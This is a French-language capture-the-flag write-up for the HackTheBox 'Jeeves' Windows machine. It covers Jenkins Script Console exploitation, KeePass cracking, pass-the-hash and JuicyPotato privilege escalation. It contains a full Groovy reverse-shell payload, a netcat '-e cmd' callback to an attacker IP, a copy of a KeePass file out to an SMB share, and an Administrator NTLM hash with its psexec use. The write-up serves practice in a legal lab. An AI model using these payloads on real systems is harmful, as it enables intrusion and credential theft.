---
description: >-
  Jeeves HackTheBox Medium Windows machine writeup covering Jenkins exploitation (Groovy Script Console), Breaking KeePass, PassTheHash (Psexec), and RottenPotato (SeImpersonatePrivilege), with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Jeeves HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/114" %}

{% hint style="warning" %}
**Skills:**

* Jenkins Exploitation (Groovy Script Console)
* Breaking KeePass
* PassTheHash (Psexec)
* RottenPotato (SeImpersonatePrivilege)
* Alternate Data Streams (ADS)
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap

<figure><img src="../../../.gitbook/assets/image (898).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (899).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.63 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{C40E6757-C774-4E02-9C5D-EEA5CEEF2468}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (80,135,445,50000)

<figure><img src="../../../.gitbook/assets/image (900).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,135,445,50000 10.10.10.63 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (902).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (903).png" alt=""><figcaption></figcaption></figure>

Le port HTTP redirige constamment vers une page `error.html`. Aucune autre information exploitable n'a été trouvée.

<figure><img src="../../../.gitbook/assets/image (904).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (905).png" alt=""><figcaption></figcaption></figure>

### Port 445 - SMB

Nous tentons d'énumérer les partages SMB avec `smbmap` et `smbclient` :

```bash
smbmap -H 10.10.10.63 -u 'null'
smbmap -H 10.10.10.63
```

```bash
smbclient -L 10.10.10.63 -N
```

Cependant, la session échoue avec l'erreur suivante :

```
session setup failed: NT_STATUS_ACCESS_DENIED
```

Nous utilisons `crackmapexec` pour collecter des informations sur la machine :

```bash
crackmapexec smb 10.10.10.63
```

Résultat :

* **OS** : Windows 10 Pro 10586 x64
* **Nom de la machine** : JEEVES
* **Domaine** : Jeeves

<figure><img src="../../../.gitbook/assets/image (906).png" alt=""><figcaption></figcaption></figure>

### **Port 50000 - Jenkins**

<figure><img src="../../../.gitbook/assets/image (907).png" alt=""><figcaption></figcaption></figure>

Nous lançons un scan de répertoires avec `gobuster` pour explorer le contenu du service HTTP :

```bash
gobuster dir -u http://10.10.10.63:50000/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 200
```

Nous découvrons le répertoire **/askjeeves**

<figure><img src="../../../.gitbook/assets/image (908).png" alt=""><figcaption></figcaption></figure>

### CMS - Jenkins

<figure><img src="../../../.gitbook/assets/image (909).png" alt=""><figcaption></figcaption></figure>

**Jenkins - Exécution de scripts Groovy**

Le CMS Jenkins est accessible et l'option **Script Console** est activée, ce qui nous permet d'exécuter des scripts Groovy.

<figure><img src="../../../.gitbook/assets/image (910).png" alt=""><figcaption></figcaption></figure>

Exemple de commande pour tester l'exécution :

```groovy
println "ipconfig".execute().text
```

<figure><img src="../../../.gitbook/assets/image (911).png" alt=""><figcaption></figcaption></figure>

### **Exploitation**

#### **Reverse Shell via Groovy Script Console**

Pour obtenir un accès à distance, nous procédons comme suit :

1. **Mettre en écoute notre machine sur le port 443** :

```bash
rlwrap nc -nvlp 443
```

2. **Exécuter le script suivant dans la console Groovy** pour établir une reverse shell :

{% code overflow="wrap" %}
```groovy
String host="10.10.14.9";
int port=443;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (912).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (913).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

## **Méthode 1 : Crackage du fichier Keepass**

Dans le répertoire **Documents** de l'utilisateur **Kosure**, nous trouvons un fichier avec l'extension **.kdbx** (fichier Keepass).

<figure><img src="../../../.gitbook/assets/{B4F89894-B8DC-43D7-8F49-C5C0AD0387CD}.png" alt=""><figcaption></figcaption></figure>

**Transfert du fichier Keepass vers notre machine hôte**\
Nous créons un serveur SMB depuis notre machine Linux pour transférer le fichier. Pour cela, nous utilisons `smbserver.py` :

```bash
smbserver.py share $(pwd) -smb2support
```

**Transfert depuis Windows**\
Depuis la machine Windows, nous copions le fichier **CEH.kdbx** vers notre machine hôte :

```powershell
copy C:\Users\kohsuke\Documents\CEH.kdbx \\10.10.14.9\share\
```

<figure><img src="../../../.gitbook/assets/image (895).png" alt=""><figcaption></figcaption></figure>

### **Extraction du hash du fichier KDBX**

Pour extraire le hash du fichier **KDBX**, nous utilisons l'outil **keepass2john**, qui fait partie de **John the Ripper** :

```bash
keepass2john CEH.kdbx
```

<figure><img src="../../../.gitbook/assets/image (896).png" alt=""><figcaption></figcaption></figure>

### **Crackage du hash**

Nous utilisons **John the Ripper** pour effectuer une attaque par force brute sur le hash extrait, avec la liste de mots de passe **rockyou.txt** :

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

Le mot de passe découvert est :

* `moonshine1`

<figure><img src="../../../.gitbook/assets/{73E24078-BE61-4C21-B2AF-291236ECEF55}.png" alt=""><figcaption></figcaption></figure>

### **Visualisation du contenu du fichier Keepass**

Nous utilisons **KeepassXC** pour ouvrir et visualiser le contenu du fichier **Keepass**

<figure><img src="../../../.gitbook/assets/{56F3C508-D64D-447F-931A-D205498BA437}.png" alt=""><figcaption></figcaption></figure>

Après avoir entré le mot de passe **moonshine1**, nous accédons à plusieurs mots de passe, dont un hash NTLM v2 pour l'utilisateur **Administrator** :

<figure><img src="../../../.gitbook/assets/{56F3C508-D64D-447F-931A-D205498BA437}.png" alt=""><figcaption></figcaption></figure>

```bash
aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00
```

#### **Vérification du hash NTLM v2 avec CrackMapExec**

Nous vérifions si le hash correspond à un compte **Administrator** avec **CrackMapExec** :

```bash
crackmapexec smb 10.10.10.63 -u 'Administrator' -H 'aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00'
```

Le hash est valide, et nous pouvons maintenant procéder à une attaque **PassTheHash**.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/{482B7D81-5A5E-419F-BF3B-4CBC713C9747}.png" alt=""><figcaption></figcaption></figure></div>

### **PassTheHash - PsExec**

Nous utilisons **PsExec** pour nous connecter à la machine cible en utilisant le hash NTLM v2 découvert. Cela nous donne des privilèges administratifs

```bash
psexec.py WORKGROUP/Administrator@10.10.10.63 -hashes :e0fb1fb85756c24235ff238cbe81fe00
```

Nous avons maintenant un accès complet en tant qu'administrateur.

<figure><img src="../../../.gitbook/assets/image (894).png" alt=""><figcaption></figcaption></figure>

## **Méthode 2 : Exploitation du privilège SeImpersonatePrivilege**

Nous avons constaté que l’utilisateur possède le privilège `SeImpersonatePrivilege`, ce qui le rend vulnérable à certaines techniques d'élévation de privilèges. La commande ci-dessous nous confirme la présence de ce privilège :

```bash
whoami /priv
```

<figure><img src="../../../.gitbook/assets/image (897).png" alt=""><figcaption></figcaption></figure>

Pour exploiter cette vulnérabilité, nous utiliserons **JuicyPotato**, un outil bien connu pour abuser de ce privilège dans le contexte Windows.

**Téléchargement des Outils Nécessaires**

{% embed url="https://github.com/ohpe/juicy-potato/releases/tag/v0.1" %}

{% embed url="https://eternallybored.org/misc/netcat/" %}

**Démarrage d'un serveur SmbFolder** sur notre machine d'attaque pour servir les fichiers:

```bash
smbserver.py share $(pwd) -smb2support
```

**Transfert des Fichiers vers la Machine Cible** en utilisant `Invoke-WebRequest`:

<pre class="language-powershell"><code class="lang-powershell"><strong>copy \\10.10.14.9\share\JP.exe
</strong>copy \\10.10.14.9\share\nc64.exe
</code></pre>

<figure><img src="../../../.gitbook/assets/{061A85D2-FCDB-4478-AE90-B9D23EC15D76}.png" alt=""><figcaption></figcaption></figure>

**Exécution de JuicyPotato pour l’Privilege Escalation**

Nous allons maintenant exécuter JuicyPotato pour obtenir une session privilégiée. La commande suivante lance JuicyPotato, qui exécute `cmd.exe` avec des privilèges élevés et initie une connexion vers notre machine d'attaque via Netcat :

```powershell
.\JP.exe -t * -l 1337 -p C:\Windows\System32\cmd.exe -a "/c C:\Windows\Temp\privesc\nc64.exe -e cmd 10.10.14.9 1234"
```

**Connexion à la Session Élevée**

Pour intercepter la connexion, nous nous mettons en écoute sur le port 1234 :

```bash
rlwrap nc -nvlp 1234
```

<figure><img src="../../../.gitbook/assets/image (2617).png" alt=""><figcaption></figcaption></figure>

## Flag root - ADS

> Les flux de données alternatifs (ADS) sont une fonctionnalité des systèmes de fichiers **NTFS** sous Windows qui permet d'associer plusieurs flux de données à un seul fichier. Ces flux supplémentaires peuvent contenir des informations cachées qui ne sont pas visibles lors de l'inspection traditionnelle du fichier. Nous allons exploiter cette fonctionnalité pour découvrir le **flag root**.

<figure><img src="../../../.gitbook/assets/image (2618).png" alt=""><figcaption></figcaption></figure>

#### **1. Vérification des flux de données alternatifs (ADS)**

Nous commençons par vérifier si le fichier **hm.txt** situé sur le bureau de l'utilisateur **Administrator** contient des flux de données alternatifs. Pour cela, nous utilisons la commande suivante :

```bash
dir /r C:\Users\Administrator\Desktop\hm.txt
```

Cette commande liste tous les flux de données alternatifs associés au fichier **hm.txt**. Si un flux de données alternatif est présent, il sera affiché.

<figure><img src="../../../.gitbook/assets/image (2619).png" alt=""><figcaption></figcaption></figure>

#### **2. Visualisation du contenu d'un flux de données alternatif**

Si nous trouvons un flux de données alternatif associé au fichier, nous pouvons afficher son contenu avec la commande suivante :

```powershell
more < C:\Users\Administrator\Desktop\hm.txt:root.txt
```

Cela nous permet de lire le contenu du flux **root.txt** et de récupérer le **flag root :)**

<figure><img src="../../../.gitbook/assets/{9BEF4608-9E98-4CFF-9CDA-891D64DD7959}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4AD5A500-5735-42FF-828E-91A1EF95374C}.png" alt="" width="524"><figcaption></figcaption></figure>
